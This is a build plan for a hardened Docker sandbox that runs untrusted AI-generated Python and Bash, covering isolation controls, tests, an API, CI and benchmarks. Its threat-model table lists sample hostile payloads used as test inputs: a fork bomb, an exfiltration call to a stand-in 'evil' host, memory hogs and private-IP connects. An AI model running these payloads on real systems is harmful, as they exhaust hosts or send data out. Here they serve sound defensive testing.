# Build plan for py-sandbox-runner

An isolated runtime that executes untrusted, AI-generated Python and Bash code inside hardened, single-use Docker containers. It is built following the practices in *The Hitchhiker's Guide to Python* (Reitz & Schlusser, 2016).

> The book dates from 2016. This plan keeps its principles and uses current tools where the book is out of date: `pyproject.toml` instead of `setup.py`, GitHub Actions instead of Travis-CI, `ruff` instead of separate flake8/pep8 tools, and Python 3.12 only. Ch 1 already recommends Python 3 for new projects.

---

## Contents

1. [Goals and non-goals](#1-goals-and-non-goals)
2. [Threat model](#2-threat-model)
3. [Phase 0: Repo setup](#phase-0-repo-setup)
4. [Phase 1: Project layout](#phase-1-project-layout)
5. [Phase 2: Core executor](#phase-2-core-executor)
6. [Phase 3: Sandbox image and seccomp profile](#phase-3-sandbox-image-and-seccomp-profile)
7. [Phase 4: Execution API](#phase-4-execution-api)
8. [Phase 5: Test suite](#phase-5-test-suite)
9. [Phase 6: Web playground](#phase-6-web-playground)
10. [Phase 7: Logging and observability](#phase-7-logging-and-observability)
11. [Phase 8: CI](#phase-8-ci)
12. [Phase 9: Load benchmarks (k6)](#phase-9-load-benchmarks-k6)
13. [Phase 10: Documentation and release](#phase-10-documentation-and-release)
14. [Order of work and milestones](#order-of-work-and-milestones)
15. [Design checklist](#design-checklist)
16. [Corrections to the README and resume copy](#corrections-to-the-readme-and-resume-copy)
17. [Book principle → project mapping](#book-principle--project-mapping)

---

## 1. Goals and non-goals

**Goals**
- Run untrusted Python or Bash code with no network, no persistent disk writes, no privilege escalation and capped resources.
- Return structured telemetry: `stdout`, `stderr`, `exit_code`, `duration_ms`, `memory_peak_bytes`, `termination_reason`.
- Leave no lingering containers. Every container is destroyed after one run.
- Handle concurrent requests safely and predictably.
- Prove each isolation control with an automated adversarial test.

**Non-goals (v1)**
- Installing packages inside the sandbox at run time (network is off).
- Persistent sessions or state between runs.
- Languages other than Python and Bash.
- Multi-host orchestration (Kubernetes, gVisor, Firecracker). Note these as future hardening work.

---

## 2. Threat model

| Threat | Example payload | Control | Test |
|---|---|---|---|
| Data exfiltration | `urllib.request.urlopen("http://evil")`, DNS lookup | `network_mode="none"` | `test_outbound_http_request_fails`, `test_outbound_dns_lookup_fails` |
| LAN scanning / lateral movement | `socket.connect(("10.0.0.1", 22))` | `network_mode="none"` | `test_connect_to_private_ip_fails` |
| Fork bomb | `:(){ :\|:& };:` / `while True: os.fork()` | `pids_limit=64` | `test_fork_bomb_is_contained_by_pids_limit` |
| Memory exhaustion | `b"x" * 10**9` | `mem_limit=128m`, `memswap_limit=128m` | `test_memory_hog_reports_oom_killed` |
| CPU starvation of the host | `while True: pass` | `nano_cpus=0.5 vCPU` + 5 s timeout | `test_infinite_loop_terminated_with_timeout_reason` |
| Disk filling / persistence | writing to `/`, `/etc`, `/home` | `read_only=True`, 16 MB `tmpfs` at `/tmp` | `test_write_outside_tmp_raises_read_only_error`, `test_tmp_write_over_16mb_fails` |
| Executing dropped binaries | write ELF to `/tmp` and run it | `tmpfs` mounted `noexec` | `test_executing_file_from_tmp_is_denied` |
| Privilege escalation | setuid binaries, `sudo`, capabilities | `cap_drop=["ALL"]`, `no-new-privileges`, UID 65534 | `test_runs_as_nobody`, `test_no_capabilities_present` |
| Dangerous syscalls | `mount`, `ptrace`, `keyctl`, `unshare` | custom seccomp profile | `test_ptrace_blocked_by_seccomp`, `test_mount_blocked` |
| Hanging process / zombie container | `sleep 9999` | wall-clock deadline + `remove(force=True)` | `test_container_removed_after_timeout` |
| Output flooding | `while True: print("x"*1000)` | cap on captured output bytes | `test_large_output_is_truncated` |
| API abuse / overload | 1,000 concurrent requests | concurrency semaphore → HTTP 429, payload size cap | `test_returns_429_when_capacity_exhausted`, `test_oversized_payload_rejected` |

**Residual risk to document:** containers share the host kernel. A kernel exploit could escape. Stronger isolation (gVisor `runsc`, Kata, Firecracker microVMs) is the path forward and should be listed in the README.

---

## Phase 0: Repo setup

*Book: Ch 2 "Properly Installing Python", Ch 3 "Isolation Tools", Ch 4 "Documentation", "Choosing a License"*

### Steps
- [ ] Install Python 3.12 via pyenv. Add a `.python-version` file.
- [ ] Create a virtual environment: `python -m venv .venv`. Never `pip install` into the system Python (Ch 3).
- [ ] Add `.gitignore` (Python template + `.venv/`, `.pytest_cache/`, `.mypy_cache/`, `.ruff_cache/`, `dist/`).
- [ ] **Add the Hitchhiker's Guide `.md` file to `.gitignore`.** It is a copyrighted book and must not be pushed to a public repo.
- [ ] Confirm `LICENSE` (MIT, a permissive license per Ch 4) and `README.md` exist.
- [ ] Add `CHANGELOG.md` and a TODO section in the README (Ch 4 "Project Documentation").
- [ ] Add `pre-commit` with hooks: `ruff check`, `ruff format`, `mypy`, unit tests (Ch 4: "Version control automation hooks are fantastic").
- [ ] Install and run Docker Desktop (macOS) and check that `docker run hello-world` works.

### To design
- Python version support policy (3.12+ only).
- Dependency pinning strategy: ranges in `pyproject.toml`, a lock file (`pip-tools` / `uv lock`) for reproducible CI.

---

## Phase 1: Project layout

*Book: Ch 4 "Structuring Your Project" (modules, packages, "Structure Is Key"), Ch 5 (HowDoI, Diamond, Requests layouts)*

### Target structure

```
py-sandbox-runner/
├── pyproject.toml              # metadata, deps, ruff/mypy/pytest config
├── README.md
├── LICENSE
├── CHANGELOG.md
├── .pre-commit-config.yaml
├── .python-version
├── src/
│   └── sandbox_runner/
│       ├── __init__.py         # __version__ + NullHandler only
│       ├── config.py           # SandboxLimits, Settings (env-driven)
│       ├── models.py           # ExecuteRequest, ExecuteResult, Language, TerminationReason
│       ├── executor.py         # Docker SDK orchestration, no HTTP knowledge
│       ├── telemetry.py        # memory peak reading, duration measurement, output truncation
│       ├── api.py              # FastAPI app + routes
│       ├── logging_config.py   # dictConfig, logs to stdout
│       └── static/
│           ├── index.html      # playground
│           ├── app.js
│           └── styles.css
├── sandbox-image/
│   ├── Dockerfile
│   └── seccomp.json
├── tests/
│   ├── conftest.py             # shared fixtures (client, leak checker)
│   ├── unit/
│   │   ├── test_models.py
│   │   ├── test_config.py
│   │   ├── test_executor_unit.py   # Docker mocked
│   │   └── test_api.py             # TestClient + mocked executor
│   └── adversarial/
│       ├── test_network_isolation.py
│       ├── test_resource_limits.py
│       ├── test_filesystem.py
│       ├── test_privileges.py
│       ├── test_seccomp.py
│       └── test_teardown.py
├── loadtest/
│   └── k6_execute.js
└── .github/
    └── workflows/
        └── ci.yml
```

### Structural rules (from the book)
- **One-way imports:** `api → executor → telemetry / config / models`. The executor never imports FastAPI. This avoids the circular dependencies and hidden coupling warned against in "Structure Is Key".
- **Thin `__init__.py`:** version string and a `NullHandler` only, as in HowDoI and Diamond.
- **No global mutable state:** pass the Docker client and limits explicitly (a dependency-injected `Executor` instance), not module-level globals ("Heavy use of global state or context").
- **No ravioli code:** a handful of cohesive modules, not dozens of tiny classes.
- **Import style:** `import sandbox_runner.models as models` / `from docker import errors`. Never `from x import *` (Table 4-1).
- Short lowercase module names, no dots or special characters (Ch 4 "Modules").

### To design
- Public API of the package: what `sandbox_runner` exposes (`Executor`, `ExecuteRequest`, `ExecuteResult`).
- Whether the executor is a class (`Executor(client, limits)`) or functions. **Recommendation:** a small class, because it holds a Docker client and limits and is easy to inject and mock.

---

## Phase 2: Core executor

*Book: Ch 4 "General Advice", "Idioms" (exception-safe contexts), "Common Gotchas", "Decorators"*

### 2.1 Configuration (`config.py`)

```python
@dataclass(frozen=True)
class SandboxLimits:
    cpu_nano: int = 500_000_000        # 0.5 vCPU
    memory: str = "128m"
    pids: int = 64
    timeout_s: float = 5.0
    tmpfs_size: str = "16m"
    max_code_bytes: int = 64 * 1024
    max_output_bytes: int = 64 * 1024
```

- Frozen dataclass: immutable, so nobody can change limits after creation (Ch 4 "Mutable and Immutable Types").
- `Settings` loaded from environment variables (image name, max concurrency, log level), following Twelve-Factor.

### 2.2 Models (`models.py`)

- `Language` enum: `python`, `bash`.
- `TerminationReason` enum: `completed`, `timeout`, `oom_killed`, `error`.
- `ExecuteRequest`: `language`, `code` (validated length ≤ `max_code_bytes`), optional `stdin`.
- `ExecuteResult`: `run_id`, `stdout`, `stderr`, `exit_code`, `duration_ms`, `memory_peak_bytes`, `termination_reason`, `stdout_truncated`, `stderr_truncated`.

### 2.3 Container launch

```python
container = client.containers.run(
    image=settings.sandbox_image,
    command=_build_command(language, code),
    network_mode="none",
    read_only=True,
    tmpfs={"/tmp": f"rw,size={limits.tmpfs_size},noexec,nosuid,nodev"},
    mem_limit=limits.memory,
    memswap_limit=limits.memory,          # equal to mem_limit → swap disabled
    nano_cpus=limits.cpu_nano,
    pids_limit=limits.pids,
    cap_drop=["ALL"],
    user="65534:65534",
    security_opt=["no-new-privileges", f"seccomp={seccomp_json}"],  # JSON contents, not a path
    labels={"app": "sandbox-runner", "run_id": run_id},
    detach=True,
    stdout=True,
    stderr=True,
)
```

### 2.4 Lifecycle with guaranteed teardown

```python
@contextmanager
def _ephemeral_container(client, **kwargs):
    container = client.containers.run(**kwargs)
    try:
        yield container
    finally:
        try:
            container.remove(force=True)
        except docker.errors.NotFound:
            pass
```

- Teardown runs whether the code succeeds, crashes, times out or the executor itself raises (Ch 4 "Exception-safe contexts").

### 2.5 Working out the result

1. Start timer: `time.perf_counter()`.
2. `container.wait(timeout=limits.timeout_s)`:
   - Returns → read `StatusCode`.
   - Raises `requests.exceptions.ReadTimeout` / `ConnectionError` → `termination_reason = timeout`, `container.kill()`.
3. `container.reload()`, then check `attrs["State"]["OOMKilled"]` → `oom_killed`.
4. Read memory peak before removal (stats API `memory_stats.max_usage`, or cgroup v2 `memory.peak`). Must be designed carefully. See the checklist.
5. `container.logs(stdout=True, stderr=False)` and `(stdout=False, stderr=True)`, then truncate to `max_output_bytes`.
6. Build **one** `ExecuteResult` and return it from one place (Ch 4 "Return values from one place").

### 2.6 Command building

- Python: `["python", "-I", "-c", code]` (`-I` = isolated mode: ignores env vars and user site-packages).
- Bash: `["bash", "-c", code]`.
- Code passed as an argument, so cap its size (Linux `MAX_ARG_STRLEN` ≈ 128 KB). Reject larger payloads at validation time.

### Book rules applied
| Rule | Implementation |
|---|---|
| Explicit is better than implicit | All limits in `SandboxLimits`, no magic numbers inline |
| Errors should never pass silently | Catch specific exceptions (`ReadTimeout`, `docker.errors.APIError`, `ImageNotFound`), log them, map to `TerminationReason.error`. No bare `except:` |
| Function arguments should be intuitive | `execute(request, *, limits=DEFAULT_LIMITS)` |
| Mutable default arguments | Never `limits={}`. Use frozen dataclass defaults |
| We are all responsible users | Internal helpers prefixed `_` |
| If the implementation is hard to explain, it's a bad idea | Each function does one step; keep `execute()` readable top to bottom |

### To design
- Exact shape of `ExecuteResult` and its JSON schema.
- Error mapping table (Docker error → HTTP status / `TerminationReason`).
- Output truncation strategy (head only vs head+tail, with a marker).
- Whether to support `stdin` input in v1.
- Pre-warmed container pool for lower latency (v2. Keep single-use containers for v1).

---

## Phase 3: Sandbox image and seccomp profile

*Book: Ch 3 "Docker"*

### Steps
- [ ] `sandbox-image/Dockerfile`:
  - Base: `python:3.12-slim` (pin by digest for reproducibility).
  - Remove unneeded tools where possible (`apt`, `curl`, `wget` if present).
  - `USER 65534:65534`.
  - No `ENTRYPOINT` tricks. The command is supplied at run time.
- [ ] Build and tag: `sandbox-runner/python:<version>`.
- [ ] `seccomp.json`: start from Docker's default profile and additionally deny `ptrace`, `mount`, `umount2`, `unshare`, `setns`, `keyctl`, `add_key`, `request_key`, `bpf`, `perf_event_open`, `userfaultfd`, `personality`, `kexec_load`, `reboot`.
- [ ] Load the profile once at start-up and pass its contents as a JSON string.

### To design
- Allowlist vs denylist seccomp. **Recommendation:** Docker default (allowlist) + extra denials.
- Image size target (< 150 MB) and which Python stdlib extras are useful to agents (e.g. `numpy`? This adds size and attack surface. Decide explicitly).
- Image update and patching process.

---

## Phase 4: Execution API

*Book: Ch 7 "Web Applications"*

### Endpoints
| Method | Path | Purpose |
|---|---|---|
| `POST` | `/v1/execute` | Run code, return `ExecuteResult` |
| `GET` | `/healthz` | Liveness: process up |
| `GET` | `/readyz` | Readiness: Docker daemon reachable, image present |
| `GET` | `/` | Serves the playground |
| `GET` | `/docs` | Auto-generated OpenAPI (FastAPI) |

### Steps
- [ ] FastAPI app factory `create_app(settings, executor)` for testability. No app-level globals.
- [ ] The Docker SDK is blocking, so run executor calls through `anyio.to_thread.run_sync`.
- [ ] Concurrency cap: `asyncio.Semaphore(settings.max_concurrency)`. If no slot frees within a short wait → **429 Too Many Requests**.
- [ ] Request validation via Pydantic (language enum, code length, UTF-8).
- [ ] Request body size limit at the server level as well as the model level.
- [ ] Startup: verify the Docker connection and image presence. Fail fast with a clear log message.
- [ ] Shutdown: on exit, remove any containers labelled `app=sandbox-runner` (cleanup).
- [ ] Run with `uvicorn sandbox_runner.api:app`.

### Example

```http
POST /v1/execute
{"language": "python", "code": "print(sum(range(10)))"}

200 OK
{
  "run_id": "3f2c…",
  "stdout": "45\n",
  "stderr": "",
  "exit_code": 0,
  "duration_ms": 412,
  "memory_peak_bytes": 9437184,
  "termination_reason": "completed",
  "stdout_truncated": false,
  "stderr_truncated": false
}
```

### To design
- Authentication (API key header) for anything beyond local use.
- Rate limiting per client (v2).
- Status code policy: a sandboxed program that times out is still a **200** with `termination_reason="timeout"`. Only infrastructure failures are 5xx.
- Max concurrency default, set from benchmark results (Phase 9).

---

## Phase 5: Test suite

*Book: Ch 4 "Testing Your Code" (tips, unittest, mock, pytest, tox)*

### Testing tips from the book, applied
- **Just one thing per test.** Each test checks one isolation property.
- **Independence is imperative.** Fixtures create fresh state. An autouse fixture checks after each test that **no** containers labelled `app=sandbox-runner` remain.
- **Precision is better than parsimony.** Long names that explain the failure: `test_fork_bomb_is_contained_by_pids_limit`.
- **Speed counts.** Two suites:
  - `tests/unit`: Docker mocked with `unittest.mock`, runs in < 2 s, runs on every save and in pre-commit.
  - `tests/adversarial`: real Docker, marked `@pytest.mark.docker`, runs in CI and before releases.
- **Debug using a test.** Every bug gets a failing test before the fix.
- **Test everything when you start and when you finish** a coding session.
- **Write a breaking test if you want to take a break.**

### Unit tests (mocked)
- Model validation: bad language, oversized code, empty code.
- Container is launched with every expected hardening kwarg (assert on the mock call). This guards against someone deleting a security option.
- Timeout path maps to `TerminationReason.timeout`, and `remove(force=True)` is called.
- OOM path maps to `oom_killed`.
- Docker `APIError` maps to `error`, and is logged, not swallowed.
- Output truncation boundaries.
- API returns 429 when the semaphore is full, 422 on invalid input.

### Adversarial tests (real Docker)
| File | Tests |
|---|---|
| `test_network_isolation.py` | outbound HTTP fails, DNS resolution fails, connecting to a private IP fails, only `lo` interface exists |
| `test_resource_limits.py` | fork bomb contained, memory hog → `oom_killed`, CPU spin → `timeout`, CPU quota respected |
| `test_filesystem.py` | write to `/` fails, write to `/tmp` succeeds, `/tmp` capped at 16 MB, exec from `/tmp` denied |
| `test_privileges.py` | `id -u` == 65534, `CapEff` == 0 in `/proc/self/status`, `NoNewPrivs` == 1, `sudo`/`su` unavailable |
| `test_seccomp.py` | `ptrace`, `mount`, `unshare` fail with EPERM |
| `test_teardown.py` | container gone after success, after timeout, after OOM, after an executor exception |

### Tooling
- `pytest`, `pytest-cov` (target ≥ 90% on `executor.py`), `pytest-asyncio` / `anyio` for API tests, `httpx` for `TestClient`.
- `tox` or `nox` for multi-version runs if more Python versions are supported later (Ch 4 / Ch 8).

### To design
- Fixture strategy for the real Docker client (session-scoped image build).
- How to skip adversarial tests cleanly when Docker is unavailable.

---

## Phase 6: Web playground

*Book: Ch 7 "Web Applications" (templating, keep it simple)*

### Features
- Language selector (Python / Bash) and a code editor (plain `<textarea>`, or CodeMirror if wanted).
- **Preset attack buttons:** Fork bomb, Infinite loop, Memory hog, Network probe, Disk write, Privilege check, Hello world.
- Results panel: stdout, stderr, exit code, duration, memory peak, and a coloured **termination reason** badge.
- Enforcement log: a running history of runs in the session showing which control stopped each attack.

### Steps
- [ ] Static HTML/CSS/JS served from `src/sandbox_runner/static` via FastAPI `StaticFiles`.
- [ ] `fetch("/v1/execute")`, then render the result. No framework needed.
- [ ] Escape all output before rendering (sandbox output is untrusted too, so prevent XSS).

### To design
- Layout and visual style (editor left, results right; badge colours per termination reason).
- Wording for each preset's explanation (what attack it is, which control blocks it).
- Real-time streaming of output (WebSocket/SSE) vs results on completion. **Recommendation:** results on completion for v1.

---

## Phase 7: Logging and observability

*Book: Ch 4 "Logging" (diagnostic vs audit, Logging vs Print, library vs application)*

### Steps
- [ ] Library code uses `logger = logging.getLogger(__name__)`. Never `print`.
- [ ] `__init__.py` adds a `NullHandler` (Requests pattern from the book).
- [ ] The application configures logging in `logging_config.py` via `logging.config.dictConfig`, writing to **stdout** (Twelve-Factor, as cited in Ch 4).
- [ ] JSON log format for machine parsing.
- [ ] **Diagnostic logs:** container create/kill/remove, Docker errors, start-up checks.
- [ ] **Audit logs:** one line per run with `run_id`, `language`, `code_sha256` (not the raw code), `termination_reason`, `exit_code`, `duration_ms`, `memory_peak_bytes`, client IP.
- [ ] Log level via env var (`LOG_LEVEL`).

### To design
- Log field schema.
- Whether to log raw code (privacy/size). **Recommendation:** hash only, with raw code behind a debug flag.
- Optional Prometheus `/metrics` (runs by reason, latency histogram) for v2.

---

## Phase 8: CI

*Book: Ch 8 "Continuous Integration", "Tox"*

### `.github/workflows/ci.yml`
1. **lint**: `ruff check`, `ruff format --check`, `mypy --strict src/`.
2. **unit**: `pytest tests/unit --cov`.
3. **adversarial**: build the sandbox image, then `pytest tests/adversarial -m docker` on `ubuntu-latest` (a real Linux kernel, so seccomp, pids and cgroup v2 behave as in production).
4. **security scan** (optional): `pip-audit` for dependencies, `trivy` for the sandbox image.

### To design
- Branch protection: require CI to pass before merging to `main`.
- Whether to run k6 in CI (nightly scheduled job, per the book's advice to run heavy suites on a schedule).

---

## Phase 9: Load benchmarks (k6)

### Steps
- [ ] `loadtest/k6_execute.js` with scenarios:
  - **Cold start:** 1 VU, sequential `print("hi")` → container start latency (p50/p95/p99).
  - **Ramp:** 1 → 50 VUs over 2 min → throughput (req/s) and latency under load.
  - **Hostile mix:** 20% infinite loops, 10% fork bombs, 70% normal → confirm normal requests stay healthy while attacks are contained.
- [ ] Thresholds, e.g. `http_req_failed < 1%` (excluding intended 429s), p95 latency target set after first measurement.
- [ ] Record hardware and Docker version with every result.
- [ ] Publish **measured** numbers in the README, not estimates.
- [ ] After each run, check that no containers are left behind.

### To design
- Target SLOs (e.g. p95 < 1.5 s for trivial code on a laptop).
- Using results to set `max_concurrency`.

---

## Phase 10: Documentation and release

*Book: Ch 4 "Documentation" (README, LICENSE, TODO, CHANGELOG, docstrings, PEP 257), Ch 6 "Shipping Great Code"*

### Steps
- [ ] **README**: purpose, architecture diagram, quickstart (`docker build …`, `pip install -e .`, `uvicorn …`), API example, isolation controls table, threat model summary, benchmark results, limitations / residual risk, TODO, license.
- [ ] Docstrings on every public function and class (PEP 257). Block comments for implementation notes only (Ch 4 "Docstring Versus Block Comments").
- [ ] `CHANGELOG.md` following Keep a Changelog. Tag `v0.1.0`.
- [ ] Packaging via `pyproject.toml` (the modern version of Ch 6's `setup.py`): build a wheel, optionally publish to TestPyPI first (Ch 6 "Use testPyPI for Testing and PyPI for Real").
- [ ] Optional: a `Dockerfile` for the API service itself, plus a `docker-compose.yml` that mounts the Docker socket. **Document clearly** that socket access is root-equivalent on the host.

### To design
- Architecture diagram (client → FastAPI → semaphore → thread pool → Docker daemon → ephemeral container).
- Versioning scheme (SemVer).

---

## Order of work and milestones

| # | Milestone | Done when |
|---|---|---|
| M0 | Repo setup | venv, pre-commit, `.gitignore` (incl. the book), CHANGELOG committed |
| M1 | Skeleton | layout, `pyproject.toml`, `config.py`, `models.py` + unit tests pass |
| M2 | Minimal executor | runs `print("hi")` in a container with `network_mode="none"` + timeout, guaranteed teardown, adversarial tests for network + teardown pass |
| M3 | Full hardening | memory, pids, CPU, read-only FS, tmpfs, cap drop, UID, no-new-privileges, seccomp, each with its own passing adversarial test |
| M4 | Telemetry | memory peak, duration, OOM detection, output truncation |
| M5 | API | `/v1/execute`, health endpoints, concurrency cap, 429, API tests |
| M6 | CI | lint, unit and adversarial jobs green on GitHub Actions |
| M7 | Playground | presets demo every control in the browser |
| M8 | Logging | JSON diagnostic + audit logs to stdout |
| M9 | Benchmarks | k6 scenarios run, numbers in README |
| M10 | Release v0.1.0 | README complete, tag pushed |

Work TDD-style: for every isolation control, write the adversarial test first, watch it fail, then add the control (Ch 4 "Testing Your Code").

---

## Design checklist

Decisions to make and write down (in the README or `docs/decisions/` ADRs):

- [ ] Python version policy (3.12+)
- [ ] Dependency locking tool (`uv` / `pip-tools`)
- [ ] Executor as class vs functions (recommend class)
- [ ] `ExecuteRequest` / `ExecuteResult` schema
- [ ] `TerminationReason` values and the exact rules for each
- [ ] Error → HTTP status mapping
- [ ] Code delivery method (argument with 64 KB cap vs stdin vs `put_archive`)
- [ ] Output cap size and truncation format
- [ ] Memory peak measurement method (stats API vs cgroup `memory.peak`) and its accuracy on short runs
- [ ] Seccomp profile contents
- [ ] Sandbox image contents (stdlib only vs extra packages)
- [ ] Max concurrency and queue/429 behaviour
- [ ] Authentication for the API
- [ ] Log schema and whether raw code is logged
- [ ] Playground layout, presets and explanatory copy
- [ ] Benchmark scenarios and SLO targets
- [ ] Docker socket exposure and the deployment security note
- [ ] Future isolation upgrade path (gVisor / Firecracker)

---

## Corrections to the README and resume copy

1. **"Rootless Docker containers"** (resume bullet): running the container as `nobody` (UID 65534) is **not** Docker's rootless mode, where the daemon itself runs without root. Either configure rootless Docker or reword to *"unprivileged, non-root containers."*
2. **"Returning structured execution telemetry in milliseconds"**: container cold start is usually hundreds of milliseconds. Replace with the measured k6 figures once Phase 9 is done.
3. **Linux-only features on macOS**: seccomp, `pids_limit` and cgroup memory accounting run inside Docker Desktop's Linux VM on a Mac. CI on Linux is the authoritative check for the adversarial suite.
4. **README wording fix**: "Enforces a strict 5 second execution deadline for any hung process is killed…" should read *"Enforces a strict 5-second execution deadline; any hung process is killed and force-removed…"*

---

## Book principle → project mapping

| Book section | Applied in |
|---|---|
| Ch 1 Picking an Interpreter: use Python 3 | Python 3.12 only |
| Ch 2/3 Isolation Tools: virtualenv, Docker | `.venv` for development, Docker for the sandbox |
| Ch 4 Code Style: PEP 8, PEP 20 | `ruff`, pre-commit, readable top-to-bottom `execute()` |
| Ch 4 Explicit is better than implicit | `SandboxLimits` dataclass, explicit kwargs to `containers.run` |
| Ch 4 Errors should never pass silently | specific exception handling + logging in the executor |
| Ch 4 Return values from one place | single `ExecuteResult` return |
| Ch 4 Exception-safe contexts | `_ephemeral_container()` context manager |
| Ch 4 Mutable default arguments | frozen dataclass defaults, no `{}` / `[]` defaults |
| Ch 4 We are all responsible users | `_private` helper naming |
| Ch 4 Structuring Your Project | `src/` layout, one-way imports, thin `__init__.py` |
| Ch 4 Mutable and Immutable Types | frozen config objects |
| Ch 4 Testing Your Code | split unit/adversarial suites, descriptive names, independence fixture, TDD |
| Ch 4 Mock | Docker mocked in unit tests |
| Ch 4 Documentation | README, LICENSE, CHANGELOG, TODO, PEP 257 docstrings |
| Ch 4 Logging | `getLogger(__name__)`, NullHandler, dictConfig, stdout, audit vs diagnostic |
| Ch 4 Choosing a License | MIT |
| Ch 5 Reading Great Code | layout modelled on HowDoI/Diamond/Requests: small modules, a utils-style `telemetry.py` |
| Ch 6 Shipping Great Code | `pyproject.toml`, wheel, TestPyPI before PyPI |
| Ch 7 Web Applications | FastAPI service + static playground |
| Ch 8 Continuous Integration / Tox | GitHub Actions pipeline, optional tox/nox |
